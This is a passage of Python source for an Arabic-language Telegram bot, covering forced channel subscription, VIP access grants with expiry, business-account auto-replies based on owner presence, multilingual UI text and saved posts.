            elif filepath == VIP_USAGE_FILE:
                conn.execute("DELETE FROM vip_usage")
                for uid_str, entry in data.items():
                    if isinstance(entry, dict):
                        conn.execute(
                            "INSERT INTO vip_usage (user_id, usage_date, count) VALUES (?, ?, ?)",
                            (str(uid_str), entry.get("date", ""), int(entry.get("count", 0))),
                        )
            elif filepath == INDEX_LOGOS_FILE:
                conn.execute("DELETE FROM index_logos")
                for ikey, lurl in data.items():
                    if isinstance(lurl, str) and lurl.strip():
                        conn.execute(
                            "INSERT INTO index_logos (index_key, logo_url) VALUES (?, ?)",
                            (str(ikey), lurl.strip()),
                        )
            elif filepath == BOT_CONFIG_FILE:
                conn.execute(
                    "INSERT OR REPLACE INTO bot_config (config_key, config_json) VALUES ('main', ?)",
                    (json.dumps(data, ensure_ascii=False),),
                )
            elif filepath == SAVED_POSTS_FILE:
                conn.execute("DELETE FROM saved_posts")
                for uid_str, plist in data.items():
                    if isinstance(plist, list):
                        conn.execute(
                            "INSERT INTO saved_posts (user_id, posts_json) VALUES (?, ?)",
                            (str(uid_str), json.dumps(plist, ensure_ascii=False)),
                        )
            elif filepath == BUSINESS_CONNECTIONS_FILE:
                conn.execute("DELETE FROM business_connections")
                for cid, cinfo in data.items():
                    if isinstance(cinfo, dict):
                        conn.execute(
                            "INSERT INTO business_connections (conn_id, info_json) VALUES (?, ?)",
                            (str(cid), json.dumps(cinfo, ensure_ascii=False)),
                        )
            conn.commit()


def list_force_channels() -> list[dict]:
    init_sqlite_storage()
    with DB_LOCK:
        with get_db_connection() as conn:
            rows = conn.execute("SELECT chat_ref, title, invite_url, added_at FROM force_channels ORDER BY rowid ASC").fetchall()
            return [dict(r) for r in rows]


def add_force_channel(raw_channel: str, custom_url: str | None = None) -> tuple[bool, str, dict | None]:
    cleaned = (raw_channel or "").strip()
    if not cleaned:
        return False, "⚠️ أرسل معرف القناة مثل <code>@mychannel</code> أو <code>-1001234567890</code>.", None
    if cleaned.startswith("https://t.me/") or cleaned.startswith("http://t.me/"):
        slug = cleaned.split("t.me/", 1)[1].split("?", 1)[0].strip("/")
        if slug and not slug.startswith("+"):
            chat_ref = f"@{slug.lstrip('@')}"
            invite_url = f"https://t.me/{slug.lstrip('@')}"
        else:
            return False, "⚠️ استخدم يوزر القناة مثل <code>@channel_name</code> أو ID القناة <code>-100...</code>.", None
    elif cleaned.startswith("@"):
        chat_ref = cleaned
        invite_url = (custom_url or "").strip() or f"https://t.me/{cleaned.lstrip('@')}"
    elif cleaned.lstrip("-").isdigit():
        chat_ref = cleaned
        invite_url = (custom_url or "").strip()
        if not invite_url:
            return False, "⚠️ عند استخدام ID القناة الرقمي، أرسل الرابط بعد مسافة مثل: <code>-1001234567890 https://t.me/+InviteHash</code>", None
    else:
        return False, "⚠️ صيغة غير صحيحة. أرسل <code>@channel_username</code> أو <code>-100... https://t.me/...</code>.", None

    if invite_url and not invite_url.startswith(("http://", "https://")):
        invite_url = f"https://t.me/{invite_url.lstrip('@')}"

    title = chat_ref
    try:
        chat_obj = bot.get_chat(chat_ref)
        if getattr(chat_obj, "title", None):
            title = chat_obj.title
        if not invite_url and getattr(chat_obj, "username", None):
            invite_url = f"https://t.me/{chat_obj.username}"
    except Exception:
        pass

    if not invite_url:
        return False, "⚠️ لم يتم العثور على رابط القناة. أرسل الرابط مثل: <code>-1001234567890 https://t.me/+abc</code>", None

    item = {
        "chat_ref": chat_ref,
        "title": title,
        "invite_url": invite_url,
        "added_at": datetime.now().strftime("%Y-%m-%d %H:%M"),
    }
    init_sqlite_storage()
    with DB_LOCK:
        with get_db_connection() as conn:
            conn.execute(
                "INSERT OR REPLACE INTO force_channels (chat_ref, title, invite_url, added_at) VALUES (?, ?, ?, ?)",
                (item["chat_ref"], item["title"], item["invite_url"], item["added_at"]),
            )
            conn.commit()
    return True, "✅ تم حفظ قناة الاشتراك الإجباري.", item


def remove_force_channel(chat_ref: str) -> bool:
    init_sqlite_storage()
    with DB_LOCK:
        with get_db_connection() as conn:
            cur = conn.execute("DELETE FROM force_channels WHERE chat_ref = ?", (chat_ref,))
            conn.commit()
            return cur.rowcount > 0


def get_unsubscribed_force_channels(user_id: int) -> list[dict]:
    if not user_id or user_id == YOUR_ID:
        return []
    channels = list_force_channels()
    if not channels:
        return []
    missing = []
    for ch in channels:
        ref = ch.get("chat_ref")
        if not ref:
            continue
        target_chat = int(ref) if ref.lstrip("-").isdigit() else ref
        try:
            member = bot.get_chat_member(target_chat, user_id)
            status = getattr(member, "status", "")
            if status not in {"creator", "administrator", "member"}:
                missing.append(ch)
        except Exception:
            missing.append(ch)
    return missing


def send_force_subscription_prompt(chat_id: int, user_id: int, missing_channels: list[dict] | None = None):
    if missing_channels is None:
        missing_channels = get_unsubscribed_force_channels(user_id)
    if not missing_channels:
        return
    kb = InlineKeyboardMarkup(row_width=1)
    for ch in missing_channels:
        btn_title = f"📢 {ch.get('title') or ch.get('chat_ref')}"
        url = ch.get("invite_url") or ""
        if url.startswith(("http://", "https://")):
            kb.add(InlineKeyboardButton(btn_title, url=url))
    kb.add(InlineKeyboardButton(tr(chat_id, "force_sub_btn_check"), callback_data="fsub_verify"))
    bot.send_message(chat_id, tr(chat_id, "force_sub_hdr"), parse_mode="HTML", reply_markup=kb)


def ensure_force_subscribed(m_or_call, is_callback: bool = False) -> bool:
    uid = None
    chat_id = None
    if hasattr(m_or_call, "from_user") and m_or_call.from_user:
        uid = m_or_call.from_user.id
    if is_callback:
        chat_id = m_or_call.message.chat.id if (m_or_call.message and m_or_call.message.chat) else uid
    else:
        chat_id = m_or_call.chat.id if (m_or_call.chat) else uid
    if not uid or uid == YOUR_ID:
        return True
    missing = get_unsubscribed_force_channels(uid)
    if not missing:
        return True
    if is_callback:
        try:
            bot.answer_callback_query(m_or_call.id, tr(chat_id or uid, "force_sub_not_done"), show_alert=True)
        except Exception:
            pass
    if chat_id:
        send_force_subscription_prompt(chat_id, uid, missing)
    return False


def is_owner_user(m_or_call) -> bool:
    uid = None
    if hasattr(m_or_call, "from_user") and m_or_call.from_user:
        uid = m_or_call.from_user.id
    elif hasattr(m_or_call, "chat") and m_or_call.chat:
        uid = m_or_call.chat.id
    elif hasattr(m_or_call, "message") and m_or_call.message and m_or_call.message.chat:
        uid = m_or_call.message.chat.id
    return uid == YOUR_ID


def escape_html_text(val):
    return (val or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def detect_phone_language(from_user) -> str:
    raw = (getattr(from_user, "language_code", None) or "").strip().lower()
    if raw:
        base = raw.replace("_", "-").split("-")[0]
        if base in SUPPORTED_LANGUAGES:
            return base
    return "ar"


def load_user_languages() -> dict:
    return load_json_dict(USER_LANGS_FILE)


def set_user_language(user_id: int, lang_code: str) -> str:
    code = lang_code if lang_code in SUPPORTED_LANGUAGES else "ar"
    langs = load_user_languages()
    langs[str(user_id)] = code
    save_json_dict(USER_LANGS_FILE, langs)
    return code


def get_user_language(user_id: int, from_user=None, auto_save_detected: bool = False) -> str:
    langs = load_user_languages()
    uid_str = str(user_id)
    if uid_str in langs and langs[uid_str] in SUPPORTED_LANGUAGES:
        return langs[uid_str]
    detected = detect_phone_language(from_user)
    if auto_save_detected and user_id:
        langs[uid_str] = detected
        save_json_dict(USER_LANGS_FILE, langs)
    return detected


def tr(chat_id: int, key: str, from_user=None, **kwargs) -> str:
    lang = get_user_language(chat_id, from_user=from_user)
    tpl = UI_TEXTS.get(lang, UI_TEXTS["ar"]).get(key) or UI_TEXTS["ar"].get(key, "")
    return tpl.format(**kwargs) if kwargs else tpl


def any_ui_button_set(key: str) -> set:
    return {UI_TEXTS[lang][key] for lang in UI_TEXTS if key in UI_TEXTS[lang]}


def build_language_picker_keyboard() -> InlineKeyboardMarkup:
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton(SUPPORTED_LANGUAGES["en"]["label"], callback_data="set_lang_en"),
        InlineKeyboardButton(SUPPORTED_LANGUAGES["ar"]["label"], callback_data="set_lang_ar"),
        InlineKeyboardButton(SUPPORTED_LANGUAGES["fr"]["label"], callback_data="set_lang_fr"),
        InlineKeyboardButton(SUPPORTED_LANGUAGES["tr"]["label"], callback_data="set_lang_tr"),
        InlineKeyboardButton(SUPPORTED_LANGUAGES["ru"]["label"], callback_data="set_lang_ru"),
    )
    return kb


def send_language_selection_prompt(chat_id: int):
    bot.send_message(
        chat_id,
        UI_TEXTS["ar"]["choose_lang"],
        parse_mode="HTML",
        reply_markup=build_language_picker_keyboard(),
    )


def build_user_welcome_bar(m, from_user=None):
    u = from_user or (m.from_user if m and m.from_user else None)
    chat_id = u.id if u else (m.chat.id if m and m.chat else 0)
    raw_name = (u.first_name or u.last_name or "Friend").strip() if u else "Friend"
    uname = f"@{u.username.lstrip('@')}" if (u and u.username) else "-"
    safe_name, safe_uname = escape_html_text(raw_name), escape_html_text(uname)
    return (
        f"╔════════════════════╗\n"
        f"   <b>{tr(chat_id, 'welcome_title', from_user=u)}</b>\n"
        f"╚════════════════════╝\n"
        f"<b>👤 {tr(chat_id, 'name_lbl', from_user=u)}:</b> <code>{safe_name}</code>\n"
        f"<b>🔗 {tr(chat_id, 'user_lbl', from_user=u)}:</b> <code>{safe_uname}</code>\n"
        f"<b>{tr(chat_id, 'pick_menu', from_user=u)}</b>"
    )


def send_main_home_for_user(chat_id: int, message_obj=None, from_user=None):
    cfg, _, _, _ = get_runtime_data()
    uname = from_user.username if from_user else None
    try:
        bot.send_photo(
            chat_id,
            photo=cfg.get("photo_url", DEFAULT_WELCOME_PHOTO),
            caption=cfg.get("caption", DEFAULT_WELCOME_CAPTION),
            parse_mode="HTML",
            reply_markup=build_welcome_inline_keyboard(chat_id),
        )
    except Exception:
        bot.send_message(
            chat_id,
            cfg.get("caption", DEFAULT_WELCOME_CAPTION),
            parse_mode="HTML",
            reply_markup=build_welcome_inline_keyboard(chat_id),
        )
    bot.send_message(
        chat_id,
        build_user_welcome_bar(message_obj, from_user=from_user),
        parse_mode="HTML",
        reply_markup=build_main_reply_keyboard(chat_id, uname),
    )


def load_users(): return load_json_dict(USERS_FILE)
def save_users(users): save_json_dict(USERS_FILE, users)


def record_user_activity(m):
    if not m or not m.chat or m.chat.id == YOUR_ID:
        return
    users, uid_str = load_users(), str(m.chat.id)
    uname = f"@{m.from_user.username.lstrip('@')}" if (m.from_user and m.from_user.username) else "لا يوجد"
    fname = (m.from_user.first_name if m.from_user and m.from_user.first_name else "مستخدم")
    if uid_str not in users:
        users[uid_str] = {"name": fname, "username": uname, "date": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
        save_users(users)
        try:
            bot.send_message(YOUR_ID, f"🔔 <b>دخل شخص جديد!</b>\n👤 {fname}\n🆔 <code>{m.chat.id}</code>\n🔗 {uname}", parse_mode="HTML")
        except Exception:
            pass
    elif uname != "لا يوجد" and users[uid_str].get("username") != uname:
        users[uid_str].update({"username": uname, "name": fname})
        save_users(users)


def load_business_connections():
    return load_json_dict(BUSINESS_CONNECTIONS_FILE)


def save_business_connections(data):
    save_json_dict(BUSINESS_CONNECTIONS_FILE, data)


def set_owner_online_status(is_online: bool, source: str = "manual"):
    with PRESENCE_LOCK:
        PRESENCE_STATE["is_online"] = bool(is_online)
        PRESENCE_STATE["last_checked_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        PRESENCE_STATE["last_check_source"] = source
        return dict(PRESENCE_STATE)


def mark_owner_manual_activity():
    with PRESENCE_LOCK:
        PRESENCE_STATE["last_manual_activity_ts"] = time.time()
        PRESENCE_STATE["last_checked_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        PRESENCE_STATE["last_check_source"] = "owner_outgoing_message"


def check_owner_online_status(conn_id: str | None = None) -> dict:
    with PRESENCE_LOCK:
        st = dict(PRESENCE_STATE)

    if conn_id:
        conns = load_business_connections()
        cinfo = conns.get(conn_id) or {}
        if "is_online" in cinfo:
            st["is_online"] = bool(cinfo.get("is_online"))
            st["last_check_source"] = f"business_connection:{conn_id}"

    elapsed_manual = time.time() - float(st.get("last_manual_activity_ts") or 0.0)
    in_cooldown = (st.get("last_manual_activity_ts") or 0.0) > 0 and elapsed_manual < BUSINESS_MANUAL_COOLDOWN_SECONDS
    st["in_manual_cooldown"] = in_cooldown
    st["seconds_since_manual"] = int(elapsed_manual) if (st.get("last_manual_activity_ts") or 0.0) > 0 else None
    return st


def should_skip_business_reply(sender_id: int | None, owner_id: int | None, conn_id: str | None = None) -> tuple[bool, str, dict]:
    st = check_owner_online_status(conn_id=conn_id)

    if owner_id and sender_id == owner_id:
        mark_owner_manual_activity()
        return True, "sender_is_owner", check_owner_online_status(conn_id=conn_id)

    if st.get("auto_reply_paused"):
        return True, "auto_reply_paused", st

    if st.get("is_online"):
        return True, "owner_is_online", st

    if st.get("in_manual_cooldown"):
        return True, "owner_recent_manual_activity", st

    return False, "", st


def send_business_message(business_connection_id, chat_id, text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "business_connection_id": business_connection_id,
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML"
    }
    resp = requests.post(url, json=payload, timeout=10)
    data = resp.json() if resp.content else {}
    if not resp.ok or not data.get("ok"):
        raise RuntimeError(f"Telegram sendBusinessMessage failed ({resp.status_code}): {data}")
    return data


def pick_auto_reply_text(incoming_text):
    clean = (incoming_text or "").strip().lower().replace("ـ", "")
    for key, reply in BUSINESS_AUTO_REPLIES.items():
        if key.lower() in clean:
            return reply
    return DEFAULT_BUSINESS_REPLY


def process_business_message_event(bmsg: dict, deliver: bool = True) -> dict:
    sender = bmsg.get("from") or {}
    if sender.get("is_bot"):
        return {"action": "ignored", "reason": "sender_is_bot"}

    conn_id = bmsg.get("business_connection_id")
    chat_obj = bmsg.get("chat") or {}
    chat_id = chat_obj.get("id")
    msg_text = bmsg.get("text", "")
    conns = load_business_connections()
    owner_id = (conns.get(conn_id) or {}).get("user_id")

    skip, reason, status_info = should_skip_business_reply(
        sender_id=sender.get("id"),
        owner_id=owner_id,
        conn_id=conn_id
    )
    if skip:
        return {
            "action": "skipped",
            "reason": reason,
            "chat_id": chat_id,
            "status": status_info
        }

    reply_txt = pick_auto_reply_text(msg_text)
    if deliver and conn_id and chat_id:
        send_business_message(conn_id, chat_id, reply_txt)

    return {
        "action": "replied" if deliver else "simulated_reply",
        "chat_id": chat_id,
        "reply_text": reply_txt,
        "status": status_info
    }


def run_business_machine_test() -> dict:
    with PRESENCE_LOCK:
        backup_state = dict(PRESENCE_STATE)

    sample_incoming = {
        "business_connection_id": "test_conn_01",
        "from": {"id": 999000111, "is_bot": False},
        "chat": {"id": 999000111},
        "text": "واش راك"
    }

    try:
        set_owner_online_status(True, source="machine_test_online")
        res_online = process_business_message_event(sample_incoming, deliver=False)

        with PRESENCE_LOCK:
            PRESENCE_STATE["is_online"] = False
            PRESENCE_STATE["auto_reply_paused"] = False
            PRESENCE_STATE["last_manual_activity_ts"] = 0.0
            PRESENCE_STATE["last_checked_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            PRESENCE_STATE["last_check_source"] = "machine_test_offline"
        res_offline = process_business_message_event(sample_incoming, deliver=False)

        passed = (
            res_online.get("action") == "skipped"
            and res_online.get("reason") == "owner_is_online"
            and res_offline.get("action") == "simulated_reply"
            and bool(res_offline.get("reply_text"))
        )
        summary = {
            "passed": passed,
            "online_test": res_online,
            "offline_test": res_offline
        }
        print(f"[MACHINE TEST] passed={passed} | online={res_online.get('action')} ({res_online.get('reason')}) | offline={res_offline.get('action')}")
        return summary
    finally:
        with PRESENCE_LOCK:
            PRESENCE_STATE.clear()
            PRESENCE_STATE.update(backup_state)


def _apply_owner_presence_action(chat_id: int, action: str):
    if action == "online":
        st = set_owner_online_status(True, source="owner_btn:online")
        bot.send_message(
            chat_id,
            f"🟢 تم تعيين حالتك كـ <b>متصل (Online)</b> — الرد الآلي متوقف حالياً.\n🕒 <code>{st['last_checked_at']}</code>",
            parse_mode="HTML",
            reply_markup=build_main_reply_keyboard(chat_id)
        )
    elif action == "offline":
        st = set_owner_online_status(False, source="owner_btn:offline")
        bot.send_message(
            chat_id,
            f"⚫ تم تعيين حالتك كـ <b>غير متصل (Offline)</b> — الرد الآلي نشط.\n🕒 <code>{st['last_checked_at']}</code>",
            parse_mode="HTML",
            reply_markup=build_main_reply_keyboard(chat_id)
        )
    elif action == "toggle_pause":
        with PRESENCE_LOCK:
            PRESENCE_STATE["auto_reply_paused"] = not bool(PRESENCE_STATE.get("auto_reply_paused"))
            paused = PRESENCE_STATE["auto_reply_paused"]
        bot.send_message(
            chat_id,
            f"{'⏸️ تم إيقاف الرد الآلي مؤقتاً.' if paused else '▶️ تم تشغيل الرد الآلي مجدداً.'}",
            parse_mode="HTML",
            reply_markup=build_main_reply_keyboard(chat_id)
        )
    elif action == "test":
        res = run_business_machine_test()
        st = check_owner_online_status()
        bot.send_message(
            chat_id,
            f"🧪 <b>نتيجة اختبار الآلة:</b> <code>{res.get('passed')}</code>\n"
            f"• عند الاتصال: <code>{res.get('online_test', {}).get('action')}</code> ({res.get('online_test', {}).get('reason')})\n"
            f"• عند عدم الاتصال: <code>{res.get('offline_test', {}).get('action')}</code>\n"
            f"• الحالة الحالية: <b>{'متصل 🟢' if st.get('is_online') else 'غير متصل ⚫'}</b>",
            parse_mode="HTML",
            reply_markup=build_main_reply_keyboard(chat_id)
        )


def load_vip_data():
    data = load_json_dict(VIP_USERS_FILE)
    data["ids"] = data.get("ids") if isinstance(data.get("ids"), dict) else {}
    data["usernames"] = data.get("usernames") if isinstance(data.get("usernames"), dict) else {}
    data["all_unlocked"] = data.get("all_unlocked") if isinstance(data.get("all_unlocked"), dict) else {}
    return data


def save_vip_data(data): save_json_dict(VIP_USERS_FILE, data)


def _is_entry_expired(entry, now_ts=None):
    if not isinstance(entry, dict):
        return False
    exp_ts = entry.get("expires_at")
    if exp_ts is None:
        return False
    try:
        cur = now_ts if now_ts is not None else time.time()
        return cur >= float(exp_ts)
    except Exception:
        return False


def _format_entry_expiry(entry):
    if not isinstance(entry, dict) or entry.get("expires_at") is None:
        return "♾️ دائم"
    try:
        dt = datetime.fromtimestamp(float(entry["expires_at"]))
        return f"⏳ حتى {dt.strftime('%Y-%m-%d %H:%M')}"
    except Exception:
        return "⏳ مؤقت"


def purge_expired_vip_entries(vip=None):
    data = vip if vip is not None else load_vip_data()
    now_ts = time.time()
    changed = False
    expired_ids = []
    for k, v in list(data.get("ids", {}).items()):
        if _is_entry_expired(v, now_ts):
            data["ids"].pop(k, None)
            data.get("all_unlocked", {}).pop(k, None)
            expired_ids.append(k)
            changed = True
    for uk, uv in list(data.get("usernames", {}).items()):
        uid_ref = str(uv.get("user_id")) if isinstance(uv, dict) and uv.get("user_id") is not None else None
        if _is_entry_expired(uv, now_ts) or (uid_ref and uid_ref in expired_ids):
            data["usernames"].pop(uk, None)
            changed = True
    if changed and vip is None:
        save_vip_data(data)
    return data, changed


def is_vip_all_features_open(user_id, username=None) -> bool:
    if not is_vip_user(user_id, username):
        return False
    vip = load_vip_data()
    key = str(user_id)
    if key in vip.get("all_unlocked", {}):
        return bool(vip["all_unlocked"][key])
    return True


def set_vip_all_features_open(user_id: int, unlocked: bool) -> bool:
    vip = load_vip_data()
    vip["all_unlocked"][str(user_id)] = bool(unlocked)
    save_vip_data(vip)
    return bool(unlocked)


def toggle_vip_all_features(user_id: int) -> bool:
    vip = load_vip_data()
    key = str(user_id)
    cur = bool(vip.get("all_unlocked", {}).get(key, True))
    vip["all_unlocked"][key] = not cur
    save_vip_data(vip)
    return not cur


def parse_duration_text(raw_dur):
    s = (raw_dur or "").strip().lower().replace("ـ", "")
    if not s:
        return None, None
    if s in {"perm", "permanent", "forever", "inf", "دائم", "دائمة", "مفتوح"}:
        return None, "دائم"

    arabic_num_words = {
        "واحد": 1, "واحدة": 1, "اثنين": 2, "اثنتين": 2, "ساعتين": 2, "يومين": 2,
        "ثلاث": 3, "ثلاثة": 3, "اربع": 4, "أربع": 4, "اربعة": 4, "أربعة": 4,
        "خمس": 5, "خمسة": 5, "ست": 6, "ستة": 6, "سبع": 7, "سبعة": 7,
        "ثمان": 8, "ثماني": 8, "ثمانية": 8, "تسع": 9, "تسعة": 9, "عشر": 10, "عشرة": 10
    }

    m = re.match(r"^(\d+(?:\.\d+)?)\s*([a-zA-Z\u0600-\u06FF]+)?$", s)
    if m:
        num_str, unit = m.group(1), (m.group(2) or "d").lower()
        val = float(num_str)
        if val <= 0:
            return None, None
        if unit in {"s", "sec", "secs", "second", "seconds", "ث", "ثانية", "ثواني", "ثوان"}:
            return int(val), f"{num_str} ثانية"
        if unit in {"min", "mins", "minute", "minutes", "د", "دقيقة", "دقائق"}:
            return int(val * 60), f"{num_str} دقيقة"
        if unit in {"h", "hr", "hrs", "hour", "hours", "س", "ساعة", "ساعات"}:
            return int(val * 3600), f"{num_str} ساعة"
        if unit in {"d", "day", "days", "ي", "يوم", "ايام", "أيام"}:
            return int(val * 86400), f"{num_str} يوم"
        if unit in {"w", "wk", "wks", "week", "weeks", "اسبوع", "أسبوع", "اسابيع", "أسابيع"}:
            return int(val * 604800), f"{num_str} أسبوع"
        if unit in {"m", "mo", "mos", "month", "months", "شهر", "اشهر", "أشهر", "شهور"}:
            return int(val * 2592000), f"{num_str} شهر"

    tokens = s.split()
    if len(tokens) == 2 and tokens[0] in arabic_num_words:
        val = arabic_num_words[tokens[0]]
        unit = tokens[1]
        if unit in {"ثانية", "ثواني", "ثوان"}:
            return val * 1, f"{val} ثانية"
        if unit in {"دقيقة", "دقائق"}:
            return val * 60, f"{val} دقيقة"
        if unit in {"ساعة", "ساعات"}:
            return val * 3600, f"{val} ساعة"
        if unit in {"يوم", "ايام", "أيام"}:
            return val * 86400, f"{val} يوم"
        if unit in {"اسبوع", "أسبوع", "اسابيع", "أسابيع"}:
            return val * 604800, f"{val} أسبوع"
        if unit in {"شهر", "اشهر", "أشهر", "شهور"}:
            return val * 2592000, f"{val} شهر"

    if s in {"ساعة", "ساعه", "1h"}:
        return 3600, "ساعة واحدة"
    if s in {"ساعتين", "2h"}:
        return 7200, "ساعتين"
    if s in {"يوم", "1d"}:
        return 86400, "يوم واحد"
    if s in {"يومين", "2d"}:
        return 172800, "يومين"
    if s in {"اسبوع", "أسبوع", "1w"}:
        return 604800, "أسبوع واحد"
    if s in {"شهر", "1m"}:
        return 2592000, "شهر واحد (30 يوم)"

    return None, None


def parse_grant_input(raw_text):
    cleaned = (raw_text or "").strip()
    if not cleaned:
        return None, None, "دائم"
    parts = cleaned.split(None, 1)
    identifier = parts[0].strip()
    if len(parts) == 1:
        return identifier, None, "دائم"
    secs, label = parse_duration_text(parts[1])
    if secs is not None:
        return identifier, secs, label
    if parts[1].strip().lower() in {"perm", "permanent", "forever", "دائم", "دائمة", "مفتوح"}:
        return identifier, None, "دائم"
    return identifier, "INVALID", parts[1].strip()


def resolve_target_user(identifier):
    cleaned = (identifier or "").strip()
    if not cleaned:
        return None, None
    users = load_users()
    if cleaned.lstrip("-").isdigit():
        uid_int = int(cleaned)
        u_info = users.get(str(uid_int), {})
        return uid_int, u_info.get("username") if u_info.get("username") != "لا يوجد" else None
    uname_clean = cleaned.lstrip("@").lower()
    for uid_str, info in users.items():
        if (info.get("username") or "").lstrip("@").lower() == uname_clean:
            try:
                return int(uid_str), f"@{uname_clean}"
            except ValueError:
                pass
    return None, f"@{uname_clean}"


def grant_vip_access(identifier, duration_seconds=None, duration_label="دائم"):
    uid_int, uname = resolve_target_user(identifier)
    vip, _ = purge_expired_vip_entries()
    now_ts = time.time()
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M")
    expires_at = (now_ts + float(duration_seconds)) if duration_seconds else None
    expires_str = datetime.fromtimestamp(expires_at).strftime("%Y-%m-%d %H:%M") if expires_at else "دائم"

    if uid_int is not None:
        vip["ids"][str(uid_int)] = {
            "username": uname or "لا يوجد",
            "granted_at": now_str,
            "duration_label": duration_label,
            "expires_at": expires_at
        }
        vip["all_unlocked"][str(uid_int)] = True
    if uname:
        vip["usernames"][uname.lstrip("@").lower()] = {
            "user_id": uid_int,
            "granted_at": now_str,
            "duration_label": duration_label,
            "expires_at": expires_at
        }
    save_vip_data(vip)
    return uid_int, uname, expires_str


def revoke_vip_access(identifier):
    uid_int, uname = resolve_target_user(identifier)
    vip, _ = purge_expired_vip_entries()
    removed = False
    if uid_int is not None and str(uid_int) in vip["ids"]:
        vip["ids"].pop(str(uid_int), None)
        vip.get("all_unlocked", {}).pop(str(uid_int), None)
        removed = True
    if uname and uname.lstrip("@").lower() in vip["usernames"]:
        vip["usernames"].pop(uname.lstrip("@").lower(), None)
        removed = True
    save_vip_data(vip)
    return removed, uid_int, uname


def is_vip_user(user_id, username=None):
    if user_id == YOUR_ID:
        return True
    vip, changed = purge_expired_vip_entries()
    active = False
    if str(user_id) in vip.get("ids", {}):
        active = True
    elif username and username.lstrip("@").lower() in vip.get("usernames", {}):
        active = True
    if changed:
        save_vip_data(vip)
    return active


def has_vip_access_for_message(m):
    uid = m.chat.id if (m and m.chat) else 0
    uname = m.from_user.username if (m and m.from_user) else None
    if uid == YOUR_ID:
        return is_vip_all_features_open(uid, uname)
    return is_vip_user(uid, uname) and is_vip_all_features_open(uid, uname)


def list_vip_members():
    vip, changed = purge_expired_vip_entries()
    if changed:
        save_vip_data(vip)
    lines = []
    for uid_str, info in vip.get("ids", {}).items():
        all_st = "✅ الكل مفتوح" if vip.get("all_unlocked", {}).get(uid_str, True) else "⛔ الكل مقفول"
        lines.append(f"• 🆔 <code>{uid_str}</code> | 🔗 {info.get('username', 'لا يوجد')} | {all_st} | {_format_entry_expiry(info)}")
    for uname_key, info in vip.get("usernames", {}).items():
        if info.get("user_id") is None or str(info.get("user_id")) not in vip.get("ids", {}):
            lines.append(f"• 🔗 @{uname_key} | 🆔 غير محدد بعد | {_format_entry_expiry(info)}")
    return lines


def build_vip_duration_keyboard(identifier):
    kb = InlineKeyboardMarkup(row_width=2)
    encoded_id = base64.urlsafe_b64encode(identifier.encode("utf-8")).decode("ascii")
    btns = [
        InlineKeyboardButton(btn_text, callback_data=f"adm_vdur_{i}_{encoded_id}")
        for i, (btn_text, _, _) in enumerate(VIP_DURATION_PRESETS)
    ]
    for i in range(0, len(btns), 2):
        kb.row(*btns[i:i + 2])
    kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_vip_menu"))
    return kb


def finalize_vip_grant_message(chat_id, identifier, duration_seconds, duration_label):
    uid_int, uname, expires_str = grant_vip_access(identifier, duration_seconds=duration_seconds, duration_label=duration_label)
    tdesc = f"🆔 <code>{uid_int}</code> | 🔗 {uname}" if (uid_int and uname) else (f"🆔 <code>{uid_int}</code>" if uid_int else f"🔗 {uname}")
    exp_line = f"⏳ ينتهي في: <b>{expires_str}</b> ({duration_label})" if duration_seconds else "♾️ الصلاحية: <b>دائمة</b>"
    bot.send_message(chat_id, f"✅ تم فتح صلاحيات النسخة المدفوعة VIP لـ: {tdesc}\n{exp_line}", parse_mode="HTML")
    if uid_int:
        try:
            u_exp = f"\n⏳ مدة الاشتراك: <b>{duration_label}</b> (حتى <code>{expires_str}</code>)" if duration_seconds else "\n♾️ مدة الاشتراك: <b>دائمة</b>"
            bot.send_message(
                uid_int,
                f"<b>🔱 مبروك! تم تفعيل صلاحيات النسخة المدفوعة VIP لحسابك، والآن ظهرت لك جميع الميزات والصلاحيات تلقائياً.</b>{u_exp}",
                parse_mode="HTML",
                reply_markup=build_main_reply_keyboard(uid_int)
            )
        except Exception:
            pass


def consume_free_shorten_quota(chat_id):
    today, usage, uid_str = datetime.now().strftime("%Y-%m-%d"), load_json_dict(VIP_USAGE_FILE), str(chat_id)
    entry = usage.get(uid_str)
    if not isinstance(entry, dict) or entry.get("date") != today:
        entry = {"date": today, "count": 0}
    if entry["count"] >= FREE_DAILY_SHORTEN_LIMIT:
        return False, 0
    entry["count"] += 1
    usage[uid_str] = entry
    save_json_dict(VIP_USAGE_FILE, usage)
    return True, FREE_DAILY_SHORTEN_LIMIT - entry["count"]


def build_vip_payment_keyboard(include_dev=True, chat_id=None):
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton(VIP_PAY_BTN_PAYPAL, callback_data="vip_pay_paypal"),
        InlineKeyboardButton(VIP_PAY_BTN_REDOTPAY, callback_data="vip_pay_redotpay"),
        InlineKeyboardButton(VIP_PAY_BTN_BARIDIMOB, callback_data="vip_pay_baridimob"),
        InlineKeyboardButton(VIP_PAY_BTN_FLEXI, callback_data="vip_pay_flexi")
    )
    if include_dev:
        kb.add(InlineKeyboardButton(tr(chat_id or 0, "dev_btn"), url=DEV_URL))
    return kb


def send_vip_locked_notice(chat_id, feature_name):
    text = tr(chat_id, "vip_locked_msg", feature=feature_name)
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_vip_payment_keyboard(include_dev=True, chat_id=chat_id))


def load_custom_logos(): return load_json_dict(INDEX_LOGOS_FILE)
def save_custom_logos(logos): save_json_dict(INDEX_LOGOS_FILE, logos)
def load_all_saved_posts(): return load_json_dict(SAVED_POSTS_FILE)
def save_all_saved_posts(data): save_json_dict(SAVED_POSTS_FILE, data)


def get_user_posts(chat_id):
    posts = load_all_saved_posts().get(str(chat_id), [])
    return posts if isinstance(posts, list) else []


def save_user_post_item(chat_id, post_obj):
    all_posts, uid = load_all_saved_posts(), str(chat_id)
    posts = all_posts.get(uid, [])
    posts = posts if isinstance(posts, list) else []
    post_obj["id"] = post_obj.get("id") or uuid.uuid4().hex[:8]
    post_obj["updated_at"] = datetime.now().strftime("%Y-%m-%d %H:%M")
    for idx, existing in enumerate(posts):
